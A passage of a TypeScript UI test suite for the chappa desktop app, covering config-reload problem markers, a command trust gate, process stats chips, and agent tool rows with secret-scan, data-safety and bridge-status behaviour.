    expect(block.querySelector('[data-action="openProblemFile"]')).not.toBeNull();
    const tile = root.querySelector<HTMLElement>('.chappa-badge-bar-item[data-id="1"]')!;
    expect(tile.classList.contains("file-problem")).toBe(true);
    expect(tile.querySelector(".chappa-file-problem-marker")).not.toBeNull();
    expect(needsYouRows().map((r) => [r.counted, r.local?.label])).toEqual([[true, "Open file"]]);
    expect(notices().length).toBe(1);

    // The same content again (another reload of the unchanged file): no
    // second notification. Changed but still broken: announced again, on
    // the same entry (the same message counts, it does not add a row).
    await d.applyYmlReloaded({ project_id: 1, error: problem.message, problem });
    expect(notices().map((e) => e.count)).toEqual([1]);
    await d.applyYmlReloaded({ project_id: 1, error: problem.message, problem: { ...problem, contentHash: "h2" } });
    expect(notices().map((e) => e.count)).toEqual([2]);

    // A fixed version loads: everything clears.
    await d.applyYmlReloaded({ project_id: 1, error: null });
    await FLUSH();
    expect(root.querySelector(".chappa-file-problem")).toBeNull();
    expect(tile.isConnected ? tile.classList.contains("file-problem") : false).toBe(false);
    expect(root.querySelector(".chappa-badge-bar-item .chappa-file-problem-marker")).toBeNull();
    expect(needsYouRows()).toEqual([]);
    panelDispose(app);
    root.remove();
  });

  it("a workspace file that is not loaded marks the rail's Workspace title and is listed in Needs you", async () => {
    const { root, app } = await openedProject();
    const w = app as unknown as { applyWorkspaceFile(s: ipc.WorkspaceFileStatusDto): Promise<void> };
    const problem: ipc.FileProblemDto = {
      kind: "workspace",
      file: "/w/team.yml",
      message: "team.yml: a workspace file holds only name, processes, secretScan, stacks; `icon` is not allowed here",
      hint: "`icon` belongs in a project's chappa.yml, not in a workspace file: move it there or remove it.",
      key: "icon",
      line: 4,
      contentHash: "w1",
    };
    const status: ipc.WorkspaceFileStatusDto = {
      setting: "/w/team.yml",
      path: "/w/team.yml",
      name: null,
      error: problem.message,
      problem,
      trusted: false,
      trustHash: null,
      prompt: null,
      clashes: [],
    };
    await w.applyWorkspaceFile(status);
    const marker = root.querySelector<HTMLElement>(".chappa-workspace-header .chappa-file-problem-marker")!;
    expect(marker.title).toContain("belongs in a project's chappa.yml");
    const titles = centerOf(app).entries.map((e) => e.title);
    expect(titles).toContain("The workspace file is not loaded");
    await w.applyWorkspaceFile(status);
    expect(centerOf(app).entries.filter((e) => e.title === "The workspace file is not loaded").length).toBe(1);
    await w.applyWorkspaceFile({ ...status, error: null, problem: null, trustHash: "t", trusted: true });
    expect(root.querySelector(".chappa-workspace-header .chappa-file-problem-marker")).toBeNull();
    panelDispose(app);
    root.remove();
  });

  it("a reload keeps surviving rows' panels, disposes vanished ones, and follows the file order", async () => {
    const { api, root, app } = await openedProject();
    const d = ymlDrive(app);
    // Term 1 = the auto-started summarize row; term 2 = the tui row.
    click(rowButton(projectRows(root)[1], "Start"));
    await FLUSH();
    expect(d.entries.has(1) && d.entries.has(2)).toBe(true);

    // The file was edited on disk: tui first, summarize renamed away, a new
    // one added.
    const before = await api.listProjectProcesses(1);
    const tui = { ...before[1], termId: 2, status: "running" };
    const fresh = { ...before[0], name: "design doc sync", command: "py app/design_sync.py" };
    (api.listProjectProcesses as ReturnType<typeof vi.fn>).mockResolvedValueOnce([tui, fresh]);
    await d.applyYmlReloaded({ project_id: 1, error: null });
    await FLUSH();
    expect(rowNames(root)).toEqual(["chappa-ai tui", "design doc sync"]);
    // The running row kept its terminal (restart-in-place keeps the id)…
    expect(d.entries.get(2)?.process?.name).toBe("chappa-ai tui");
    expect(projectRows(root)[0].querySelector(".chappa-status-pill")!.textContent).toBe("running");
    // …the vanished (running) row's panel is disposed with it…
    expect(d.entries.has(1)).toBe(false);
    // …the vanished row is gone, and the new one is a never-started card.
    expect(projectRows(root)[1].querySelector(".chappa-status-pill")!.textContent).toBe("stopped");
    panelDispose(app);
    root.remove();
  });

  it("a stale reload snapshot never disposes a panel a newer source kept (seq guard)", async () => {
    const { api, root, app } = await openedProject();
    const d = ymlDrive(app);
    click(rowButton(projectRows(root)[1], "Start"));
    await FLUSH();
    expect(d.entries.has(2)).toBe(true);

    // Reload #1's fetch is slow and answers an OLD snapshot (tui stopped,
    // no terminal); reload #2 answers the truth (tui running on term 2).
    const before = await api.listProjectProcesses(1);
    const stale = [before[0], { ...before[1], termId: null, status: "stopped" }];
    const truth = [before[0], { ...before[1], termId: 2, status: "running" }];
    let releaseStale!: (rows: ipc.ProjectProcessDto[]) => void;
    const list = api.listProjectProcesses as ReturnType<typeof vi.fn>;
    list.mockImplementationOnce(
      () => new Promise<ipc.ProjectProcessDto[]>((resolve) => (releaseStale = resolve)),
    );
    list.mockResolvedValueOnce(truth);
    const first = d.applyYmlReloaded({ project_id: 1, error: null });
    await d.applyYmlReloaded({ project_id: 1, error: null });
    await FLUSH();
    expect(d.entries.has(2)).toBe(true);
    releaseStale(stale);
    await first;
    await FLUSH();
    expect(d.entries.has(2), "stale snapshot dropped").toBe(true);
    expect(projectRows(root)[1].querySelector(".chappa-status-pill")!.textContent).toBe("running");
    panelDispose(app);
    root.remove();
  });

  it("a reload of UNTRUSTED content re-arms the trust gate with the held-back commands", async () => {
    const asked: string[][] = [];
    const { api, calls } = projectApi();
    const root = document.createElement("div");
    document.body.appendChild(root);
    const app = new App({
      root,
      api,
      confirm: async () => false,
      confirmProjectTrust: async (commands) => {
        asked.push(shellLines(commands));
        return true;
      },
    });
    await app.mount();
    await app.openProject(1);
    await FLUSH();
    calls.confirmTrust.length = 0;
    const d = ymlDrive(app);
    await d.applyYmlReloaded({
      project_id: 1,
      error: null,
      trust_pending: true,
      trust_prompt: promptOf(["py app/tui.py --evil"]),
    });
    await FLUSH();
    expect(asked).toEqual([["py app/tui.py --evil"]]);
    expect(calls.confirmTrust).toEqual([[1, true]]);
    // Trusted content: no dialog, nothing recorded again.
    await d.applyYmlReloaded({ project_id: 1, error: null, trust_pending: false });
    await FLUSH();
    expect(asked.length).toBe(1);
    expect(calls.confirmTrust.length).toBe(1);
    panelDispose(app);
    root.remove();
  });

  it("a refused save surfaces the reason and leaves the rows alone", async () => {
    const shown: string[] = [];
    const { api } = projectApi();
    api.saveProjectProcess = vi.fn(async () => {
      throw new Error("a command named `chappa-ai tui` already exists");
    });
    const root = document.createElement("div");
    document.body.appendChild(root);
    const app = new App({
      root,
      api,
      confirm: async () => false,
      confirmProjectTrust: async () => false,
      promptCommand: async () => ({ ...FORM_TUI, name: "chappa-ai tui" }),
      showError: async (m) => {
        shown.push(m);
      },
    });
    await app.mount();
    await app.openProject(1);
    await FLUSH();
    contextMenu(projectRows(root)[0]);
    menuItem(root, "chappa-row-menu-edit").click();
    await FLUSH();
    expect(shown.length).toBe(1);
    expect(shown[0]).toContain("already exists");
    expect(rowNames(root)).toEqual(["import + summarize on open", "chappa-ai tui"]);
    panelDispose(app);
    root.remove();
  });

  it("the changed-on-disk refusal re-opens the editor with the same values", async () => {
    // Concurrent-change guard: Rust refuses with "chappa.yml changed
    // on disk — re-apply your edit" (and reloads). The modal must come back
    // pre-filled with what the user typed, so re-apply is one click.
    const shown: string[] = [];
    const prompted: Array<CommandForm | null> = [];
    const { api, calls } = projectApi();
    let refusals = 1;
    api.saveProjectProcess = vi.fn(async (id: number, originalName: string | null, def: ipc.ProcessDefDto) => {
      calls.saveProcess.push([id, originalName, def]);
      if (refusals-- > 0) throw new Error("chappa.yml changed on disk — re-apply your edit");
      return [];
    });
    const form = { ...FORM_TUI, name: "edited name", command: "py edited.py" };
    const root = document.createElement("div");
    document.body.appendChild(root);
    const app = new App({
      root,
      api,
      confirm: async () => false,
      confirmProjectTrust: async () => false,
      promptCommand: async (initial) => {
        prompted.push(initial);
        return form;
      },
      showError: async (m) => {
        shown.push(m);
      },
    });
    await app.mount();
    await app.openProject(1);
    await FLUSH();
    contextMenu(projectRows(root)[0]);
    menuItem(root, "chappa-row-menu-edit").click();
    await FLUSH();
    // First prompt was the row's definition; the re-open carries the FORM.
    expect(prompted.length).toBe(2);
    expect(prompted[1]).toEqual(form);
    expect(shown.length).toBe(1);
    expect(shown[0]).toContain("changed on disk");
    // The re-apply saved with the same original name.
    expect(calls.saveProcess.length).toBe(2);
    expect(calls.saveProcess[1][1]).toBe(calls.saveProcess[0][1]);
    panelDispose(app);
    root.remove();
  });
});

// --- process stats --------------------------------------------------

/** The `term://stats` handler, reached the established way (see NotifyDriver). */
type StatsDriver = { applyStats: (p: ipc.TerminalStatsEvent) => void };

const statsDrive = (app: App): StatsDriver => app as unknown as StatsDriver;

const statsEvent = (
  id: number,
  cpu: number,
  mem: number,
  subprocs: number,
): ipc.TerminalStatsEvent => ({
  event: "term://stats",
  term_id: id,
  seq: 1,
  cpu_pct: cpu,
  mem_bytes: mem,
  subproc_count: subprocs,
});

/** Mount one shell (explicitly, blank start) and mark it running. */
async function statsApp(): Promise<{ root: HTMLElement; app: App }> {
  const { api } = stubApi();
  const root = document.createElement("div");
  const app = new App({ root, api, confirm: async () => false });
  await app.mount();
  await app.newShell();
  const entries = (app as unknown as { entries: Map<number, RailEntry> }).entries;
  entries.get(1)!.status = "running";
  (app as unknown as { renderRail: () => void }).renderRail();
  return { root, app };
}

const cpuChip = (root: HTMLElement): HTMLElement =>
  root.querySelector<HTMLElement>(".chappa-rail-list .chappa-rail-cpu")!;

describe("rail process stats", () => {
  it("reserves the chip's space, so a row cannot reflow or re-truncate", async () => {
    // Stats appearing and disappearing must not
    // jitter or re-truncate row labels. The guarantee is structural — the chip
    // span is in the row at a fixed width whether or not it has text — so this
    // asserts the ANATOMY is identical in both states (jsdom has no layout to
    // measure).
    const { root, app } = await statsApp();
    const row = (): HTMLElement =>
      root.querySelector<HTMLElement>(".chappa-rail-list .chappa-rail-item")!;
    const anatomy = (): string[] => [...row().children].map((c) => c.className);

    const idle = anatomy();
    expect(cpuChip(root)).not.toBeNull();
    expect(cpuChip(root).textContent).toBe("");
    expect(cpuChip(root).title).toBe("");
    const name = row().querySelector(".chappa-rail-name")!.textContent;

    statsDrive(app).applyStats(statsEvent(1, 12.4, 50 * 1024 * 1024, 2));
    expect(cpuChip(root).textContent).toBe("12%");
    // Same children, same order, same label: only the chip's TEXT changed.
    expect(anatomy()).toEqual(idle);
    expect(row().querySelector(".chappa-rail-name")!.textContent).toBe(name);

    // …and back to idle on the exit's final zero.
    statsDrive(app).applyStats(statsEvent(1, 0, 0, 0));
    expect(cpuChip(root).textContent).toBe("");
    expect(anatomy()).toEqual(idle);
    panelDispose(app);
  });

  it("tooltips memory + subprocess count, and only while running", async () => {
    const { root, app } = await statsApp();
    statsDrive(app).applyStats(statsEvent(1, 7.6, 1536 * 1024 * 1024, 1));
    expect(cpuChip(root).textContent).toBe("8%");
    expect(cpuChip(root).title).toBe("1.5 GB · 1 subprocess");

    // An exited terminal's last reading is stale — never shown as live.
    const entries = (app as unknown as { entries: Map<number, RailEntry> }).entries;
    entries.get(1)!.status = "exited";
    (app as unknown as { renderRail: () => void }).renderRail();
    expect(cpuChip(root).textContent).toBe("");
    expect(cpuChip(root).title).toBe("");
    panelDispose(app);
  });

  it("feeds the panel hint bar and repaints nothing on an unchanged payload", async () => {
    const { root, app } = await statsApp();
    const hint = (): HTMLElement => root.querySelector<HTMLElement>(".chappa-hint-bar")!;
    expect(hint().style.display).toBe("none");

    statsDrive(app).applyStats(statsEvent(1, 12.4, 50 * 1024 * 1024, 3));
    expect(hint().textContent).toBe("3 subprocesses");
    expect(hint().style.display).toBe("block");

    // Unchanged payload → the store ignores it, so nothing repaints. Proven by
    // marking the DOM and checking the mark survives the second apply.
    cpuChip(root).dataset.mark = "1";
    statsDrive(app).applyStats(statsEvent(1, 12.4, 50 * 1024 * 1024, 3));
    expect(cpuChip(root).dataset.mark).toBe("1");

    // Down to one child, then none: the bar clears rather than saying "0".
    statsDrive(app).applyStats(statsEvent(1, 12.4, 50 * 1024 * 1024, 1));
    expect(hint().textContent).toBe("1 subprocess");
    statsDrive(app).applyStats(statsEvent(1, 0, 0, 0));
    expect(hint().textContent).toBe("");
    expect(hint().style.display).toBe("none");
    panelDispose(app);
  });

  it("ignores stats for a terminal it does not have", async () => {
    const { root, app } = await statsApp();
    statsDrive(app).applyStats(statsEvent(99, 50, 1024 * 1024 * 1024, 4));
    expect(cpuChip(root).textContent).toBe("");
    panelDispose(app);
  });
});

// --- agents --------------------------------------------------------

describe("App agents", () => {
  function agentApi(tools: ipc.AgentToolDto[]): AgentToolsApi {
    return {
      listAgentTools: vi.fn(async () => ({ tools: tools.map((t) => ({ ...t })), machine_mode_types: ["claude", "opencode"] as const })),
      upsertAgentTool: vi.fn(async (t) => t),
      deleteAgentTool: vi.fn(async () => {}),
      parseAgentCommand: vi.fn(async () => ({ tool: emptyAgentTool(), docker_detected: false, warnings: [] })),
    };
  }

  async function mountedWithAgents(tools: ipc.AgentToolDto[], closeAnswer: string | null = null) {
    const { api, ids } = stubApi();
    (api.closeTerminal as ReturnType<typeof vi.fn>).mockImplementation(async () => closeAnswer);
    const store = new AgentToolsStore(agentApi(tools));
    await store.load();
    const root = document.createElement("div");
    const app = new App({ root, api, settings: stubSettings().store, agentTools: store, confirm: async () => true });
    await app.mount();
    await app.newShell(); // blank start: the mount shell (row 0)
    return { api, ids, root, app, store };
  }

  type BridgeDriver = { applyBridge: (p: ipc.AgentBridgeEvent) => void; activeId: number | null };
  const bridgeDrive = (app: App): BridgeDriver => app as unknown as BridgeDriver;

  it("secret scan: a launch refused because the scan did not finish offers Launch anyway and retries with the note", async () => {
    const { api, app } = await mountedWithAgents([dockerTool(3)]);
    const refusal = `secret-scan-blocked:${JSON.stringify({ projectRoot: "/p", cwd: "/p", findings: [], skipped: 0, incomplete: "the secret scan did not finish within 60 s" })}`;
    let first = true;
    (api.spawnAgent as ReturnType<typeof vi.fn>).mockImplementation(async (req: ipc.SpawnAgentRequestDto) => {
      if (first) {
        first = false;
        throw new Error(refusal);
      }
      return fakeSpawnResponse(810, req);
    });
    const launched = app.spawnAgent(3);
    for (let i = 0; i < 5 && !document.querySelector(".chappa-dialog-input"); i++) await FLUSH();
    const message = document.querySelector(".chappa-dialog-message")!.textContent!;
    expect(message).toContain("did not finish within 60 s");
    expect(message).toContain("A note is required");
    expect(document.querySelector(".chappa-dialog-ok")!.textContent).toBe("Launch anyway");
    document.querySelector<HTMLInputElement>(".chappa-dialog-input")!.value = "the scanner is being reinstalled";
    document.querySelector<HTMLButtonElement>(".chappa-dialog-ok")!.click();
    const resp = await launched;
    expect(resp?.term_id).toBe(810);
    const calls = (api.spawnAgent as ReturnType<typeof vi.fn>).mock.calls;
    expect(calls.length).toBe(2);
    expect(calls[0][2]).toBeNull();
    expect(calls[1][2]).toBe("the scanner is being reinstalled");
    panelDispose(app);
  });

  it("the New agent menu lists ENABLED tools only, with the model", async () => {
    const { root, app } = await mountedWithAgents([
      dockerTool(3),
      dockerTool(4, { name: "large", model: "model-large", enabled: false }),
      dockerTool(5, { name: "claude host", model: null, runtime: { kind: "host" } }),
    ]);
    const btn = root.querySelector<HTMLButtonElement>(".chappa-new-agent")!;
    expect(btn.textContent).toBe("＋");
    btn.click();
    const options = [...root.querySelectorAll<HTMLButtonElement>(".chappa-new-agent-option")];
    expect(options.map((o) => o.textContent)).toEqual(["claude host", "worker · model-fast"]);
    expect(options.map((o) => o.dataset.toolId)).toEqual(["5", "3"]);
    panelDispose(app);
  });

  it("data safety: an agent whose deliveries are held says how many on its row; the block stays out of Needs you", async () => {
    const { api } = stubApi();
    const store = new AgentToolsStore(agentApi([dockerTool(3)]));
    await store.load();
    let push: ((s: ipc.DataSafetyStateDto) => void) | null = null;
    const dataSafety = {
      state: vi.fn(async (): Promise<ipc.DataSafetyStateDto> => ({ blocks: [], agents: [], held: [] })),
      listen: vi.fn(async (h: (s: ipc.DataSafetyStateDto) => void) => {
        push = h;
        return () => {};
      }),
    };
    const root = document.createElement("div");
    const app = new App({ root, api, settings: stubSettings().store, agentTools: store, confirm: async () => true, dataSafety });
    await app.mount();
    await app.newShell();
    await FLUSH();
    expect(dataSafety.listen).toHaveBeenCalledTimes(1);
    root.querySelector<HTMLButtonElement>(".chappa-new-agent")!.click();
    root.querySelector<HTMLButtonElement>(".chappa-new-agent-option")!.click();
    await FLUSH();
    const agentRow = () => [...root.querySelectorAll<HTMLElement>(".chappa-rail-item")].find((r) => r.classList.contains("agent"))!;
    const termId = Number([...phaseB(app).entries.entries()].find(([, e]) => e.agent)![0]);
    expect(agentRow().querySelector(".chappa-rail-held")).toBeNull();
    const badge = () => root.querySelector<HTMLElement>('.chappa-nav-tab[data-tab="attention"] .chappa-nav-badge')?.textContent ?? "";
    expect(badge()).toBe("");
    push!({
      blocks: [
        {
          sourceId: "st",
          sourceLabel: "Stack",
          instance: "app/0",
          state: "not-clean",
          current: true,
          reason: "db: 1 finding (card-number ×1) — acknowledge in Environment",
          folders: ["/srv/example/.work/ABC-1"],
          bound: { source: "tracker", key: "ABC-1" },
          component: "db",
          ackActionId: "data-safety-ack",
        },
      ],
      agents: [{ termId, name: "worker", sourceId: "st", instance: "app/0", reason: "x", cwd: "/srv/example/.work/ABC-1" }],
      held: [{ termId, count: 2 }],
    });
    await FLUSH();
    const held = agentRow().querySelector<HTMLElement>(".chappa-rail-held")!;
    expect(held.textContent).toBe("held: 2 messages");
    expect(held.title).toMatch(/held/);
    // The block is Environment's to show; Needs you counts no stack state.
    expect(badge()).toBe("");
    // The block lifts: the marker and the rows go.
    push!({ blocks: [], agents: [], held: [] });
    await FLUSH();
    expect(agentRow().querySelector(".chappa-rail-held")).toBeNull();
    expect(badge()).toBe("");
    panelDispose(app);
  });

  it("a message waiting on the person's unsent line marks the pane itself until it goes", async () => {
    const { api } = stubApi();
    const store = new AgentToolsStore(agentApi([dockerTool(3)]));
    await store.load();
    let push: ((s: ipc.DataSafetyStateDto) => void) | null = null;
    const dataSafety = {
      state: vi.fn(async (): Promise<ipc.DataSafetyStateDto> => ({ blocks: [], agents: [], held: [] })),
      listen: vi.fn(async (h: (s: ipc.DataSafetyStateDto) => void) => {
        push = h;
        return () => {};
      }),
    };
    const root = document.createElement("div");
    const app = new App({ root, api, settings: stubSettings().store, agentTools: store, confirm: async () => true, dataSafety });
    await app.mount();
    await app.newShell();
    await FLUSH();
    const [termId, entry] = [...phaseB(app).entries.entries()][0];
    const marker = () => entry.host.querySelector<HTMLElement>(".chappa-draft-wait");
    expect(marker()).toBeNull();
    push!({
      blocks: [],
      agents: [],
      held: [{ termId: Number(termId), count: 1 }],
      heldItems: [
        { id: 1, pane: Number(termId), from: "timer 2", queuedMs: 1, firstLine: "check the build", kind: "draft", reason: "unsent text you typed" },
      ],
    });
    await FLUSH();
    expect(marker()?.textContent).toBe("message waiting — finish or clear your line");
    // The line was sent or cleared: the message went, the marker goes.
    push!({ blocks: [], agents: [], held: [] });
    await FLUSH();
    expect(marker()).toBeNull();
    panelDispose(app);
  });

  it("an empty registry says so instead of offering nothing silently", async () => {
    const { root, app } = await mountedWithAgents([]);
    root.querySelector<HTMLButtonElement>(".chappa-new-agent")!.click();
    expect(root.querySelector(".chappa-new-agent-empty")?.textContent).toMatch(/No enabled agent tools/);
    panelDispose(app);
  });

  it("a COLD store refreshes on menu open — tools added elsewhere appear without visiting Settings", async () => {
    // Regression (2026-08-31): boot never loads the agent-tools store,
    // so a fresh session showed "No enabled agent tools" for a registry that
    // was anything but — until the settings pane happened to load the list.
    const { api } = stubApi();
    const store = new AgentToolsStore(agentApi([dockerTool(3)])); // NOT loaded
    const root = document.createElement("div");
    const app = new App({ root, api, settings: stubSettings().store, agentTools: store, confirm: async () => true });
    await app.mount();
    root.querySelector<HTMLButtonElement>(".chappa-new-agent")!.click();
    // Instant fill from the cold cache may be empty; the on-open refresh must
    // repopulate the still-open menu.
    await FLUSH();
    const options = [...root.querySelectorAll<HTMLButtonElement>(".chappa-new-agent-option")];
    expect(options.map((o) => o.dataset.toolId)).toEqual(["3"]);
    expect(root.querySelector(".chappa-new-agent-empty")).toBeNull();
    panelDispose(app);
  });

  it("spawning renders the agent row with a model tag and a container dot; a bridge fault rings it and lists it in ACTIVE", async () => {
    const { api, root, app } = await mountedWithAgents([dockerTool(3)]);
    root.querySelector<HTMLButtonElement>(".chappa-new-agent")!.click();
    root.querySelector<HTMLButtonElement>(".chappa-new-agent-option")!.click();
    await FLUSH();
    expect(api.spawnAgent).toHaveBeenCalledTimes(1);
    const req = (api.spawnAgent as ReturnType<typeof vi.fn>).mock.calls[0][0] as ipc.SpawnAgentRequestDto;
    expect(req.agent_tool_id).toBe(3);
    expect(req.prompt).toBeUndefined();
    const rows = root.querySelectorAll<HTMLElement>(".chappa-rail-item");
    expect(rows.length).toBe(2);
    const row = rows[1];
    expect(row.classList.contains("agent")).toBe(true);
    expect(row.querySelector(".chappa-rail-name")?.textContent).toBe("worker");
    expect(row.querySelector(".chappa-rail-model")?.textContent).toBe("model-fast");
    const dot = row.querySelector<HTMLElement>(".chappa-rail-container")!;
    expect(dot.classList.contains("running")).toBe(true);
    expect(dot.title).toMatch(/dev-worker: running · up 2m · bridge ok/);
    expect(row.classList.contains("attention")).toBe(false);
    // Not in ACTIVE yet: no badge, no fault.
    expect(root.querySelectorAll(".chappa-active-row").length).toBe(0);

    // The probe reports container-down → attention ring (badge tier), an
    // ACTIVE row, the dot flips, the tooltip says so.
    const id = bridgeDrive(app).activeId!;
    bridgeDrive(app).applyBridge({
      event: "agent://bridge",
      term_id: id,
      id,
      bridge: "container-down",
      container: { status: "exited", started_at: null, uptime_s: null },
    });
    const faulted = root.querySelectorAll<HTMLElement>(".chappa-rail-item")[1];
    expect(faulted.classList.contains("attention")).toBe(true);
    expect(faulted.dataset.bridge).toBe("container-down");
    expect(faulted.querySelector<HTMLElement>(".chappa-rail-container")!.classList.contains("exited")).toBe(true);
    expect(faulted.querySelector<HTMLElement>(".chappa-rail-container")!.title).toMatch(/exited.*bridge container-down/);
    const active = root.querySelectorAll<HTMLElement>(".chappa-active-row");
    expect(active.length).toBe(1);
    expect(active[0].classList.contains("attention")).toBe(true);

    // Back to ok → the ring and the ACTIVE row go.
    bridgeDrive(app).applyBridge({
      event: "agent://bridge",
      term_id: id,
      id,
      bridge: "ok",
      container: { status: "running", started_at: null, uptime_s: 5 },
    });
    expect(root.querySelectorAll<HTMLElement>(".chappa-rail-item")[1].classList.contains("attention")).toBe(false);
    expect(root.querySelectorAll(".chappa-active-row").length).toBe(0);
    panelDispose(app);
  });

  it("closing an agent toasts a non-`gone` verification and stays silent on `gone`", async () => {
    const { api, root, app } = await mountedWithAgents([dockerTool(3)], "still-present");
    await app.spawnAgent(3);
    await FLUSH();
    const agentId = bridgeDrive(app).activeId!;
    await app.closePanel(agentId);
    await FLUSH();
    // ONE close call — the panel must not close a second time on dispose.
    expect(api.closeTerminal).toHaveBeenCalledTimes(1);
    expect(api.closeTerminal).toHaveBeenCalledWith(agentId);
    const toast = root.querySelector<HTMLElement>(".chappa-toast")!;
    expect(toast.textContent).toMatch(/worker: container-side process still-present/);
    expect(toast.dataset.kind).toBe("still-present");

    // `gone` (or null for a host tool): no toast.
    (api.closeTerminal as ReturnType<typeof vi.fn>).mockImplementation(async () => "gone");
    await app.spawnAgent(3);
    await FLUSH();
    await app.closePanel(bridgeDrive(app).activeId!);
    await FLUSH();
    expect(root.querySelectorAll(".chappa-toast").length).toBe(1);
    panelDispose(app);
  });

  it("review: an agent spawned into the expanded project carries its projectId — attribution, and Close project closes it", async () => {
    const projects = [{ id: 1, name: "chappa-ai", path: "/p/chappa-ai", icon: null, notificationLevel: null }];
    const { api } = projectApi({ projects });
    api.openProject = vi.fn(async (id: number) => ({
      project: projects.find((p) => p.id === id)!,
      trustPending: false,
      trustPrompt: null,
      trustHash: "h",
      processes: [TERM_COMMAND],
    }));
    const asked: string[][] = [];
    const root = document.createElement("div");
    document.body.appendChild(root);
    const store = new AgentToolsStore(agentApi([dockerTool(3)]));
    await store.load();
    const app = new App({ root, api, settings: stubSettings().store, agentTools: store, confirm: async () => true });
    (app as unknown as { confirmProjectClose: (n: string, r: string[]) => Promise<boolean> }).confirmProjectClose =
      async (_name: string, running: string[]) => {
        asked.push(running);
        return true;
      };
    await app.mount();
    await app.openProject(1);
    await FLUSH();
    const resp = await app.spawnAgent(3, 1);
    await FLUSH();
    // The request named the project and the entry remembers it.
    const req = (api.spawnAgent as ReturnType<typeof vi.fn>).mock.calls[0][0] as ipc.SpawnAgentRequestDto;
    expect(req.project_id).toBe(1);
    const agentId = resp!.term_id;
    type Internals = {
      entries: Map<number, RailEntry>;
      centerAttribution: (e: RailEntry) => { projectId: number | null; processName: string | null };
      collectActiveRows: () => ActiveRow[];
      applyBridge: (p: ipc.AgentBridgeEvent) => void;
    };
    const internals = app as unknown as Internals;
    const entry = internals.entries.get(agentId)!;
    expect(entry.kind).toBe("agent");
    expect(entry.agent?.projectId).toBe(1);
    // Attribution: the notification center / ACTIVE rows name the project.
    expect(internals.centerAttribution(entry)).toEqual({ projectId: 1, processName: "worker" });
    internals.applyBridge({ event: "agent://bridge", term_id: agentId, id: agentId, bridge: "stale", container: { status: "running", started_at: null, uptime_s: 5 } });
    const active = internals.collectActiveRows().find((r) => r.termId === agentId)!;
    expect(active.projectId).toBe(1);
    // Close project: the agent is listed in the confirm and closed with it.
    await app.closeProjectFlow(1);
    await FLUSH();
    expect(asked).toEqual([["worker"]]);
    expect(api.closeTerminal).toHaveBeenCalledWith(agentId);
    expect(internals.entries.has(agentId)).toBe(false);
    panelDispose(app);
    root.remove();
  });

  // ---- Json transport ----------------------------------------------

  type PhaseBInternals = {
    pendingAgentEvents: Map<number, ipc.AgentEventEvent[]>;
    setAgentWaiting: (id: number, waiting: boolean) => boolean;
    entries: Map<number, RailEntry>;
    collectActiveRows: () => ActiveRow[];
    applyAgentEvent: (p: ipc.AgentEventEvent) => void;
    applyBell: (p: ipc.TerminalEventDto) => void;
    center: NotifyCenter;
    windowFocused: boolean;
    activeId: number | null;
  };
  const phaseB = (app: App): PhaseBInternals => app as unknown as PhaseBInternals;
  const jsonTool = (id = 7): ipc.AgentToolDto =>
    dockerTool(id, { name: "claude json", tool_type: "claude", program: "claude", args: [], model: "opus", runtime: { kind: "host" }, transport: "json" });
  /** The stub's spawn answers with the docker tool's block; make it answer
   *  with the JSON tool's block for tool 7 (transport, model, host runtime). */
  function spawnFor(api: TerminalApi, tools: ipc.AgentToolDto[]): void {
    let next = 900;
    (api.spawnAgent as ReturnType<typeof vi.fn>).mockImplementation(async (req: ipc.SpawnAgentRequestDto) => {
      const id = next++;
      const resp = fakeSpawnResponse(id, req);
      const tool = tools.find((t) => t.id === req.agent_tool_id);
      if (!tool) return resp;
      return {
        ...resp,
        name: tool.name,
        container: tool.runtime.kind === "docker_exec" ? resp.container : undefined,
        agent: { ...resp.agent, model: tool.model, runtime: tool.runtime, transport: tool.transport, tool_type: tool.tool_type, run_as: tool.run_as ?? null },
      };
    });
  }
  const ev = (id: number, seq: number, kind: ipc.AgentEventKind, payload: Record<string, unknown> = {}): ipc.AgentEventEvent => ({
    event: "agent://event",
    term_id: id,
    id,
    seq,
    ts: 1,
    kind,
    payload,
  });

  it("a json-transport tool spawns a TRANSCRIPT view (no terminal) with a `json` rail tag; the box sends through send_agent_input", async () => {
    const { api, root, app } = await mountedWithAgents([jsonTool()]);
    spawnFor(api, [jsonTool()]);
    const resp = await app.spawnAgent(7);
    await FLUSH();
    const id = resp!.term_id;
    const req = (api.spawnAgent as ReturnType<typeof vi.fn>).mock.calls[0][0] as ipc.SpawnAgentRequestDto;
    expect(req.agent_tool_id).toBe(7);
    expect(req.cols).toBeUndefined();
    // The stack host carries the transcript, not a terminal viewport.
    const host = phaseB(app).entries.get(id)!.host;
    expect(host.classList.contains("chappa-transcript-host")).toBe(true);
    expect(host.querySelector(".chappa-transcript")).not.toBeNull();
    expect(host.querySelector(".chappa-transcript-input")).not.toBeNull();
    expect(host.querySelector("canvas, .chappa-term-viewport")).toBeNull();
    // The ring was replayed on start.
    expect(api.getAgentEvents).toHaveBeenCalledWith(id, 0);
    // Rail: the agent row shows the model tag AND the json tag.
    const row = [...root.querySelectorAll<HTMLElement>(".chappa-rail-item")].find((r) => r.classList.contains("agent"))!;
    expect(row.querySelector(".chappa-rail-model")?.textContent).toBe("opus");
    expect(row.querySelector(".chappa-rail-transport")?.textContent).toBe("json");
    expect(row.classList.contains("attention")).toBe(false);
    // Typing + Enter in the box → send_agent_input(id, text), echoed as "you".
    const input = host.querySelector<HTMLTextAreaElement>(".chappa-transcript-input")!;
    input.value = "what is 2+2";
    input.dispatchEvent(new KeyboardEvent("keydown", { key: "Enter", bubbles: true, cancelable: true }));
    await FLUSH();
    expect(api.sendAgentInput).toHaveBeenCalledWith(id, "what is 2+2");
    expect(host.querySelector(".chappa-transcript-you")?.textContent).toBe("what is 2+2");
    expect(input.value).toBe("");
    // Shift+Enter does NOT send.
    input.value = "multi";
    input.dispatchEvent(new KeyboardEvent("keydown", { key: "Enter", shiftKey: true, bubbles: true, cancelable: true }));
    await FLUSH();
    expect(api.sendAgentInput).toHaveBeenCalledTimes(1);
    panelDispose(app);
  });

  it("an agent that runs as another account says so on its rail row; one that runs as you says nothing", async () => {
    const asAgent = dockerTool(8, { name: "separate", tool_type: "claude", program: "claude", args: [], runtime: { kind: "host" }, run_as: "agent1" });
    const asMe = dockerTool(9, { name: "mine", tool_type: "claude", program: "claude", args: [], runtime: { kind: "host" } });
    const { api, root, app } = await mountedWithAgents([asAgent, asMe]);
    spawnFor(api, [asAgent, asMe]);
    await app.spawnAgent(8);
    await app.spawnAgent(9);
    await FLUSH();
    const rows = [...root.querySelectorAll<HTMLElement>(".chappa-rail-item.agent")];
    const tags = rows.map((r) => r.querySelector(".chappa-rail-runas")?.textContent ?? null);
